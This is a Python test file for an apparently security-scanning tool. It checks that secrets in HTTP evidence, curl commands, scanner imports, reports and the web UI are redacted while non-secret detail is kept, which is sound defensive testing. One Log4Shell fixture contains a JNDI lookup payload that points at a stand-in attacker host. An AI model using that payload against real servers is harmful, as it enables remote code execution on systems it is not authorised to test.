"""
Phase D — evidence redaction and the Finding↔Evidence relationship.

The governing rule: destroy secrets, preserve semantics. An analyst must still
be able to read redacted evidence and understand what was sent and what came
back — so these tests assert both that secrets are gone AND that benign detail
survives.
"""

import json

import pytest
import pytest_asyncio
from sqlalchemy import select
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

from lynexpt.artifacts.evidence_redaction import (
    REDACTED,
    redact_body,
    redact_curl_command,
    redact_evidence_content,
    redact_header_value,
    redact_http_message,
    redact_url,
    truncate_excerpt,
)
from lynexpt.models.base import Base
from lynexpt.models.evidence import Evidence, EvidenceType
from lynexpt.models.finding import Finding
from lynexpt.models.scan import Scan, ScanStatus
from lynexpt.models.target import Target, TargetType


# ---------------------------------------------------------------------------
# 1. Header redaction
# ---------------------------------------------------------------------------
def test_authorization_bearer_token_redacted():
    out = redact_header_value("Authorization", "Bearer eyJhbGciOiJIUzI1NiJ9.abc.def")
    assert "eyJhbGciOiJIUzI1NiJ9" not in out
    assert REDACTED in out
    # The scheme survives — knowing it was Bearer is useful and is not a secret.
    assert "Bearer" in out


def test_basic_auth_redacted():
    out = redact_header_value("Authorization", "Basic dXNlcjpwYXNzd29yZA==")
    assert "dXNlcjpwYXNzd29yZA==" not in out
    assert "Basic" in out
    assert REDACTED in out


def test_cookie_header_redacted():
    out = redact_header_value("Cookie", "session=abc123; user=admin")
    assert "abc123" not in out
    assert out == REDACTED


def test_set_cookie_header_redacted():
    out = redact_header_value("Set-Cookie", "SESSIONID=xyz789; HttpOnly")
    assert "xyz789" not in out


def test_api_key_header_redacted():
    assert "sk-secret" not in redact_header_value("X-API-Key", "sk-secret-value-123")


def test_proxy_authorization_redacted():
    out = redact_header_value("Proxy-Authorization", "Basic cHJveHk6cGFzcw==")
    assert "cHJveHk6cGFzcw==" not in out


def test_benign_headers_not_redacted():
    """Over-redaction destroys evidence value; benign headers must pass through."""
    for name, value in [
        ("Content-Type", "application/json"),
        ("User-Agent", "Mozilla/5.0"),
        ("Accept", "text/html"),
        ("Host", "example.com"),
        ("Content-Length", "1234"),
        ("Server", "nginx/1.18.0"),
        ("X-Powered-By", "PHP/8.1"),
    ]:
        assert redact_header_value(name, value) == value


def test_header_redaction_is_case_insensitive():
    assert REDACTED in redact_header_value("AUTHORIZATION", "Bearer tok123456789")
    assert REDACTED in redact_header_value("cookie", "s=1")


# ---------------------------------------------------------------------------
# 2. URL / query-string redaction
# ---------------------------------------------------------------------------
def test_query_string_secret_redacted():
    out = redact_url("https://example.com/api?api_key=secret123&page=2")
    assert "secret123" not in out
    assert "page=2" in out, "benign parameters must survive"


def test_multiple_query_secrets_redacted():
    out = redact_url("https://ex.com/a?token=t1&password=p1&id=42")
    assert "t1" not in out and "p1" not in out
    assert "id=42" in out


def test_url_without_secrets_unchanged():
    url = "https://example.com/search?q=test&page=1"
    assert redact_url(url) == url


def test_url_without_query_unchanged():
    assert redact_url("https://example.com/path") == "https://example.com/path"


def test_url_path_preserved_when_redacting():
    out = redact_url("https://example.com/admin/users?token=abc")
    assert "/admin/users" in out
    assert "abc" not in out


# ---------------------------------------------------------------------------
# 3. Body redaction — JSON, nested JSON, form-encoded
# ---------------------------------------------------------------------------
def test_json_password_field_redacted():
    out = redact_body('{"username": "admin", "password": "hunter2"}')
    assert "hunter2" not in out
    assert "admin" in out, "non-secret fields must survive"


def test_nested_json_token_redacted():
    body = json.dumps(
        {
            "user": {"name": "alice", "credentials": {"access_token": "tok-abc-123"}},
            "meta": {"page": 1},
        }
    )
    out = redact_body(body)
    assert "tok-abc-123" not in out
    assert "alice" in out
    assert "page" in out


def test_json_array_of_secrets_redacted():
    body = json.dumps({"items": [{"api_key": "k1"}, {"api_key": "k2"}]})
    out = redact_body(body)
    assert "k1" not in out and "k2" not in out


def test_deeply_nested_secret_redacted():
    body = json.dumps({"a": {"b": {"c": {"d": {"secret": "deep-value-xyz"}}}}})
    assert "deep-value-xyz" not in redact_body(body)


def test_form_encoded_password_redacted():
    out = redact_body("username=admin&password=hunter2&remember=1")
    assert "hunter2" not in out
    assert "admin" in out


def test_jwt_in_body_redacted():
    body = '{"data": "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signature"}'
    assert "eyJhbGciOiJIUzI1NiJ9" not in redact_body(body)


def test_benign_json_body_unchanged_semantically():
    body = '{"status": "ok", "count": 42, "items": ["a", "b"]}'
    out = redact_body(body)
    assert json.loads(out) == json.loads(body)


def test_malformed_json_does_not_crash():
    out = redact_body('{"broken": ')
    assert isinstance(out, str)


def test_empty_body_handled():
    assert redact_body("") == ""


# ---------------------------------------------------------------------------
# 4. Full HTTP message redaction
# ---------------------------------------------------------------------------
RAW_REQUEST = (
    "POST /api/login?api_key=leaked123 HTTP/1.1\r\n"
    "Host: example.com\r\n"
    "User-Agent: nuclei\r\n"
    "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig\r\n"
    "Cookie: session=supersecret; theme=dark\r\n"
    "Content-Type: application/json\r\n"
    "\r\n"
    '{"username": "admin", "password": "hunter2"}'
)


def test_http_request_secrets_removed():
    out = redact_http_message(RAW_REQUEST)
    for secret in ["eyJhbGciOiJIUzI1NiJ9", "supersecret", "hunter2", "leaked123"]:
        assert secret not in out, f"{secret!r} leaked into redacted evidence"


def test_http_request_semantics_preserved():
    """Method, path, protocol, and benign headers must survive redaction."""
    out = redact_http_message(RAW_REQUEST)
    assert out.startswith("POST ")
    assert "/api/login" in out
    assert "HTTP/1.1" in out
    assert "Host: example.com" in out
    assert "User-Agent: nuclei" in out
    assert "Content-Type: application/json" in out
    assert "admin" in out, "non-secret body fields must survive"


RAW_RESPONSE = (
    "HTTP/1.1 200 OK\r\n"
    "Server: nginx/1.18.0\r\n"
    "Set-Cookie: SESSIONID=abc123xyz; HttpOnly\r\n"
    "Content-Type: application/json\r\n"
    "\r\n"
    '{"token": "secret-token-value", "user": "alice"}'
)


def test_http_response_secrets_removed():
    out = redact_http_message(RAW_RESPONSE)
    assert "abc123xyz" not in out
    assert "secret-token-value" not in out


def test_http_response_status_and_headers_preserved():
    out = redact_http_message(RAW_RESPONSE)
    assert "HTTP/1.1 200 OK" in out
    assert "Server: nginx/1.18.0" in out
    assert "alice" in out


def test_http_message_without_body():
    msg = "GET / HTTP/1.1\r\nHost: example.com\r\nAuthorization: Bearer tok123456\r\n"
    out = redact_http_message(msg)
    assert "tok123456" not in out
    assert "Host: example.com" in out


def test_http_message_lf_only_newlines():
    msg = "GET / HTTP/1.1\nHost: example.com\nCookie: s=secret999\n\nbody"
    out = redact_http_message(msg)
    assert "secret999" not in out
    assert "Host: example.com" in out


def test_empty_http_message():
    assert redact_http_message("") == ""


# ---------------------------------------------------------------------------
# 5. curl command redaction
# ---------------------------------------------------------------------------
def test_curl_command_header_redacted():
    cmd = (
        "curl -X POST -H 'Authorization: Bearer sk-live-abc123' "
        "-H 'Content-Type: application/json' 'https://example.com/api'"
    )
    out = redact_curl_command(cmd)
    assert "sk-live-abc123" not in out
    assert "Content-Type: application/json" in out
    assert "https://example.com/api" in out


def test_curl_command_data_redacted():
    cmd = """curl -d '{"password": "hunter2"}' 'https://example.com/login'"""
    out = redact_curl_command(cmd)
    assert "hunter2" not in out


def test_curl_command_url_query_redacted():
    cmd = "curl 'https://example.com/api?api_key=leaked999&page=1'"
    out = redact_curl_command(cmd)
    assert "leaked999" not in out
    assert "page=1" in out


# ---------------------------------------------------------------------------
# 6. Dispatch + truncation
# ---------------------------------------------------------------------------
def test_dispatch_by_evidence_type():
    assert "hunter2" not in redact_evidence_content(RAW_REQUEST, "http_request")
    assert "abc123xyz" not in redact_evidence_content(RAW_RESPONSE, "http_response")


def test_dispatch_generic_scrubs_loose_tokens():
    out = redact_evidence_content("Found Bearer abcdef1234567890 in header", "matched_text")
    assert "abcdef1234567890" not in out


def test_truncate_excerpt_long_content():
    text, truncated = truncate_excerpt("A" * 5000, max_length=100)
    assert truncated is True
    assert len(text) < 200
    assert "5000 bytes total" in text


def test_truncate_excerpt_short_content():
    text, truncated = truncate_excerpt("short", max_length=100)
    assert truncated is False
    assert text == "short"


# ---------------------------------------------------------------------------
# 7. NucleiImporter evidence extraction — synthetic fixture
# ---------------------------------------------------------------------------
NUCLEI_RECORD = {
    "template_id": "CVE-2021-44228",
    "template_path": "http/cves/2021/CVE-2021-44228.yaml",
    "name": "Apache Log4j RCE",
    "severity": "critical",
    "description": "Log4Shell remote code execution",
    "host": "example.com",
    "matched_at": "https://example.com/api?token=leaked-token-abc",
    "url": "https://example.com/api?token=leaked-token-abc",
    "ip": "93.184.216.34",
    "timestamp": "2026-01-15T10:30:00Z",
    "matcher_name": "log4j-detect",
    "cve": "CVE-2021-44228",
    "cwe": "CWE-502",
    "extracted_results": ["jndi:ldap://attacker.example/a", "version 2.14.1"],
    "request": RAW_REQUEST,
    "response": RAW_RESPONSE,
    "curl_command": "curl -H 'Authorization: Bearer sk-live-secret999' 'https://example.com/api'",
}


def _nuclei_import():
    from lynexpt.importers import NucleiImporter
    from lynexpt.scanners.base import ScannerResult

    sr = ScannerResult(
        tool="nuclei",
        command=["nuclei", "-u", "https://example.com"],
        exit_code=0,
        stdout="",
        stderr="",
        execution_time=1.0,
    )
    sr.raw_findings = [NUCLEI_RECORD]
    return NucleiImporter().build_import_result(sr, target="example.com")


def test_nuclei_evidence_types_extracted():
    result = _nuclei_import()
    assert len(result.findings) == 1
    types = {e.evidence_type for e in result.findings[0].evidence}
    assert "http_request" in types
    assert "http_response" in types
    assert "curl_command" in types
    assert "matched_text" in types
    assert "extracted_value" in types
    assert "metadata" in types


def test_nuclei_finding_fields_preserved():
    finding = _nuclei_import().findings[0]
    assert finding.tool_rule_id == "CVE-2021-44228"
    assert finding.matcher == "log4j-detect"
    assert finding.cve == "CVE-2021-44228"
    assert finding.cwe == "CWE-502"
    assert finding.severity == "critical"


def test_nuclei_evidence_fully_redacted():
    """No secret from the raw exchange may survive into evidence content."""
    finding = _nuclei_import().findings[0]
    blob = "\n".join(e.content or "" for e in finding.evidence)
    for secret in [
        "eyJhbGciOiJIUzI1NiJ9",  # JWT in Authorization
        "supersecret",  # cookie value
        "hunter2",  # request body password
        "abc123xyz",  # Set-Cookie value
        "secret-token-value",  # response body token
        "sk-live-secret999",  # curl Authorization
        "leaked-token-abc",  # URL query token
    ]:
        assert secret not in blob, f"{secret!r} leaked into nuclei evidence"


def test_nuclei_finding_url_redacted():
    finding = _nuclei_import().findings[0]
    assert "leaked-token-abc" not in (finding.url or "")


def test_nuclei_evidence_marked_redacted_and_unvalidated():
    """
    Evidence presence means the scanner captured something — never that the
    finding was independently validated.
    """
    finding = _nuclei_import().findings[0]
    for ev in finding.evidence:
        assert ev.redacted is True
        assert ev.validated is False, "importers must never claim validation"


def test_nuclei_extracted_results_preserved():
    finding = _nuclei_import().findings[0]
    extracted = next(e for e in finding.evidence if e.evidence_type == "extracted_value")
    assert "version 2.14.1" in extracted.content


def test_nuclei_scan_context_preserved():
    finding = _nuclei_import().findings[0]
    context = next(e for e in finding.evidence if e.evidence_type == "metadata")
    assert "93.184.216.34" in context.content
    assert "2026-01-15" in context.content
    assert "CVE-2021-44228.yaml" in context.content


def test_nuclei_artifact_command_redacted():
    """The stored command must not leak an Authorization header."""
    from lynexpt.importers import NucleiImporter
    from lynexpt.scanners.base import ScannerResult

    sr = ScannerResult(
        tool="nuclei",
        command=[
            "nuclei",
            "-u",
            "https://example.com",
            "-H",
            "Authorization: Bearer sk-cmd-secret777",
        ],
        exit_code=0,
        stdout='{"template-id":"x"}\n',
        stderr="",
        execution_time=1.0,
    )
    sr.raw_findings = []
    result = NucleiImporter().build_import_result(sr, target="example.com")

    assert len(result.raw_artifacts) == 1
    assert "sk-cmd-secret777" not in (result.raw_artifacts[0].command or "")


@pytest.mark.parametrize(
    "tool,module,cls_name,fmt",
    [
        ("subfinder", "lynexpt.importers.subfinder", "SubfinderImporter", "jsonl"),
        ("httpx", "lynexpt.importers.httpx", "HttpxImporter", "jsonl"),
        ("nmap", "lynexpt.importers.nmap", "NmapImporter", "xml"),
        ("ffuf", "lynexpt.importers.ffuf", "FfufImporter", "json"),
    ],
)
def test_all_importers_redact_command(tool, module, cls_name, fmt):
    """Every importer must redact the command before storing artifact metadata."""
    import importlib

    from lynexpt.scanners.base import ScannerResult

    cls = getattr(importlib.import_module(module), cls_name)
    sr = ScannerResult(
        tool=tool,
        command=[
            tool,
            "-u",
            "https://example.com",
            "-H",
            "Authorization: Bearer leak-me-not-12345",
        ],
        exit_code=0,
        stdout="some output",
        stderr="",
        execution_time=1.0,
    )
    sr.raw_findings = []
    result = cls().build_import_result(sr, target="example.com")

    assert len(result.raw_artifacts) == 1
    assert result.raw_artifacts[0].artifact_format == fmt
    assert "leak-me-not-12345" not in (result.raw_artifacts[0].command or "")


# ---------------------------------------------------------------------------
# 8. Finding ↔ Evidence relationship, persisted
# ---------------------------------------------------------------------------
@pytest_asyncio.fixture()
async def db():
    eng = create_async_engine("sqlite+aiosqlite:///:memory:", echo=False)
    async with eng.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    factory = async_sessionmaker(eng, expire_on_commit=False)
    yield factory
    await eng.dispose()


_seed_n = 0


async def _seed(factory):
    global _seed_n
    _seed_n += 1
    host = f"ev{_seed_n}.example.com"
    async with factory() as s:
        t = Target(
            name=f"t{_seed_n}",
            target=host,
            target_type=TargetType.DOMAIN,
            authorized=True,
            scope=host,
        )
        s.add(t)
        await s.flush()
        scan = Scan(target_id=t.id, profile="balanced", status=ScanStatus.COMPLETED)
        s.add(scan)
        await s.flush()
        await s.commit()
        return t.id, scan.id


@pytest.mark.asyncio
async def test_finding_supports_multiple_evidence(db, tmp_path):
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister

    tid, sid = await _seed(db)
    result = _nuclei_import()

    async with db() as s:
        pr = await ImportPersister().persist(
            result,
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    assert pr.findings_created == 1
    assert pr.evidence_created >= 5

    async with db() as s:
        finding = (await s.execute(select(Finding).where(Finding.scan_id == sid))).scalars().one()
        evidence = (
            (await s.execute(select(Evidence).where(Evidence.finding_id == finding.id)))
            .scalars()
            .all()
        )
        assert len(evidence) >= 5
        assert all(e.finding_id == finding.id for e in evidence)


@pytest.mark.asyncio
async def test_persisted_evidence_carries_no_secrets(db, tmp_path):
    """The definitive check: nothing secret reaches the evidence table."""
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister

    tid, sid = await _seed(db)
    async with db() as s:
        await ImportPersister().persist(
            _nuclei_import(),
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        rows = (await s.execute(select(Evidence))).scalars().all()
        blob = "\n".join(r.content or "" for r in rows)

    for secret in [
        "eyJhbGciOiJIUzI1NiJ9",
        "supersecret",
        "hunter2",
        "abc123xyz",
        "secret-token-value",
        "sk-live-secret999",
        "leaked-token-abc",
    ]:
        assert secret not in blob, f"{secret!r} was persisted to the evidence table"


@pytest.mark.asyncio
async def test_persisted_evidence_links_to_artifact(db, tmp_path):
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister
    from lynexpt.models.raw_artifact import RawArtifact

    tid, sid = await _seed(db)
    result = _nuclei_import()

    # Add an artifact record so there is a row for the evidence to link against.
    from lynexpt.importers.result import RawArtifactRecord

    result.raw_artifacts.append(
        RawArtifactRecord(
            tool="nuclei",
            artifact_format="jsonl",
            content=b'{"template-id": "CVE-2021-44228"}\n',
            target="example.com",
        )
    )

    async with db() as s:
        await ImportPersister().persist(
            result,
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        artifact = (await s.execute(select(RawArtifact))).scalars().one()
        linked = (
            (await s.execute(select(Evidence).where(Evidence.artifact_id == artifact.id)))
            .scalars()
            .all()
        )
        assert len(linked) >= 1, "nuclei evidence should reference its raw artifact"


@pytest.mark.asyncio
async def test_large_evidence_truncated_with_original_size(db, tmp_path):
    """A huge response is truncated for display but its true size is recorded."""
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister, NucleiImporter
    from lynexpt.scanners.base import ScannerResult

    tid, sid = await _seed(db)
    huge = "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n" + ("X" * 200_000)
    record = dict(NUCLEI_RECORD, response=huge)

    sr = ScannerResult(
        tool="nuclei", command=["nuclei"], exit_code=0, stdout="", stderr="", execution_time=1.0
    )
    sr.raw_findings = [record]
    result = NucleiImporter().build_import_result(sr, target="example.com")

    async with db() as s:
        await ImportPersister().persist(
            result,
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        row = (
            (
                await s.execute(
                    select(Evidence).where(Evidence.evidence_type == EvidenceType.HTTP_RESPONSE)
                )
            )
            .scalars()
            .one()
        )
        assert row.truncated is True
        assert row.original_size >= 200_000
        assert len(row.content) < 200_000


@pytest.mark.asyncio
async def test_nmap_creates_no_evidence_or_findings(db, tmp_path):
    """Phase A invariant holds: nmap produces services and observations only."""
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister, NmapImporter
    from lynexpt.models.observation import Observation
    from lynexpt.models.service import Service
    from lynexpt.scanners.base import ScannerResult

    tid, sid = await _seed(db)
    sr = ScannerResult(
        tool="nmap",
        command=["nmap"],
        exit_code=0,
        stdout="<nmaprun></nmaprun>",
        stderr="",
        execution_time=1.0,
    )
    sr.raw_findings = [
        {
            "hostname": "example.com",
            "ip": "1.2.3.4",
            "port": 443,
            "protocol": "tcp",
            "state": "open",
            "service_name": "ssl/http",
            "product": "nginx",
            "version": "1.18",
            "extra_info": "TLSv1.3",
        }
    ]
    result = NmapImporter().build_import_result(sr, target="example.com")

    async with db() as s:
        await ImportPersister().persist(
            result,
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        assert len((await s.execute(select(Service))).scalars().all()) == 1
        assert len((await s.execute(select(Observation))).scalars().all()) == 1
        assert (await s.execute(select(Finding))).scalars().all() == []
        assert (await s.execute(select(Evidence))).scalars().all() == []


def test_nmap_service_detail_preserved():
    """Service metadata is retained on the Service row, not promoted to a Finding."""
    from lynexpt.importers import NmapImporter
    from lynexpt.scanners.base import ScannerResult

    sr = ScannerResult(
        tool="nmap", command=["nmap"], exit_code=0, stdout="", stderr="", execution_time=1.0
    )
    sr.raw_findings = [
        {
            "hostname": "example.com",
            "port": 22,
            "protocol": "tcp",
            "state": "open",
            "service_name": "ssh",
            "product": "OpenSSH",
            "version": "8.9",
            "extra_info": "Ubuntu",
        }
    ]
    result = NmapImporter().build_import_result(sr, target="example.com")

    assert result.findings == []
    service = result.services[0]
    assert service.product == "OpenSSH"
    assert service.version == "8.9"
    assert service.extra_info == "Ubuntu"


# ---------------------------------------------------------------------------
# 9. Reports must not expose secrets
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_json_report_has_no_secrets(db, tmp_path):
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister
    from lynexpt.reporting.json_report import generate_json_report

    tid, sid = await _seed(db)
    async with db() as s:
        await ImportPersister().persist(
            _nuclei_import(),
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        path = await generate_json_report(sid, s, tmp_path / "reports")

    text = path.read_text()
    for secret in [
        "eyJhbGciOiJIUzI1NiJ9",
        "supersecret",
        "hunter2",
        "abc123xyz",
        "secret-token-value",
        "sk-live-secret999",
        "leaked-token-abc",
    ]:
        assert secret not in text, f"{secret!r} leaked into the JSON report"


@pytest.mark.asyncio
async def test_json_report_separates_evidence_and_artifacts(db, tmp_path):
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister
    from lynexpt.importers.result import RawArtifactRecord
    from lynexpt.reporting.json_report import generate_json_report

    tid, sid = await _seed(db)
    result = _nuclei_import()
    result.raw_artifacts.append(
        RawArtifactRecord(
            tool="nuclei",
            artifact_format="jsonl",
            content=b'{"template-id": "x"}\n',
            target="example.com",
        )
    )

    async with db() as s:
        await ImportPersister().persist(
            result,
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        path = await generate_json_report(sid, s, tmp_path / "reports")

    data = json.loads(path.read_text())

    # Findings, evidence, and artifact references are distinct sections.
    assert len(data["security_findings"]) == 1
    assert len(data["security_findings"][0]["evidence"]) >= 5
    assert len(data["raw_artifacts"]) == 1

    artifact = data["raw_artifacts"][0]
    assert artifact["sha256"] is not None
    assert artifact["path"] is not None
    # A reference, never the file contents.
    assert "content" not in artifact

    assert data["summary"]["total_evidence"] >= 5
    assert data["summary"]["total_raw_artifacts"] == 1


@pytest.mark.asyncio
async def test_html_report_has_no_secrets(db, tmp_path):
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister
    from lynexpt.reporting.html_report import generate_html_report

    tid, sid = await _seed(db)
    async with db() as s:
        await ImportPersister().persist(
            _nuclei_import(),
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async with db() as s:
        path = await generate_html_report(sid, s, tmp_path / "reports")

    text = path.read_text()
    for secret in [
        "eyJhbGciOiJIUzI1NiJ9",
        "supersecret",
        "hunter2",
        "sk-live-secret999",
        "leaked-token-abc",
    ]:
        assert secret not in text, f"{secret!r} leaked into the HTML report"


# ---------------------------------------------------------------------------
# 10. UI must not expose secrets
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_scan_detail_page_has_no_secrets(tmp_path, monkeypatch):
    """
    Render the real scan detail page for a scan whose nuclei evidence came from
    a secret-laden exchange, and assert the HTML carries none of those secrets.
    """
    from fastapi.testclient import TestClient
    from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

    from lynexpt.core.database import get_session
    from lynexpt.core.scope import ScopeEngine
    from lynexpt.importers import ImportPersister
    from lynexpt.importers.result import RawArtifactRecord
    from lynexpt.main import app

    eng = create_async_engine("sqlite+aiosqlite:///:memory:", echo=False)
    async with eng.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    factory = async_sessionmaker(eng, expire_on_commit=False)

    async with factory() as s:
        target = Target(
            name="ui",
            target="uitest.example.com",
            target_type=TargetType.DOMAIN,
            authorized=True,
            scope="uitest.example.com",
        )
        s.add(target)
        await s.flush()
        scan = Scan(target_id=target.id, profile="balanced", status=ScanStatus.COMPLETED)
        s.add(scan)
        await s.flush()
        await s.commit()
        tid, sid = target.id, scan.id

    result = _nuclei_import()
    result.raw_artifacts.append(
        RawArtifactRecord(
            tool="nuclei",
            artifact_format="jsonl",
            content=b'{"template-id": "CVE-2021-44228"}\n',
            target="example.com",
            command="nuclei -u https://example.com -H 'Authorization: Bearer sk-live-secret999'",
        )
    )

    async with factory() as s:
        await ImportPersister().persist(
            result,
            sid,
            tid,
            ScopeEngine(["example.com"], [], []),
            s,
            artifact_dir=tmp_path / "artifacts",
        )
        await s.commit()

    async def _override():
        async with factory() as s:
            yield s

    app.dependency_overrides[get_session] = _override
    try:
        with TestClient(app) as client:
            response = client.get(f"/scans/{sid}")
    finally:
        app.dependency_overrides.pop(get_session, None)
        await eng.dispose()

    assert response.status_code == 200
    html = response.text

    for secret in [
        "eyJhbGciOiJIUzI1NiJ9",
        "supersecret",
        "hunter2",
        "abc123xyz",
        "secret-token-value",
        "sk-live-secret999",
        "leaked-token-abc",
    ]:
        assert secret not in html, f"{secret!r} was rendered into the scan detail page"

    # The page should still show the evidence and artifact sections.
    assert "Evidence" in html
    assert "Raw Artifacts" in html
    assert "scanner-reported" in html, "evidence must be labelled as unvalidated"
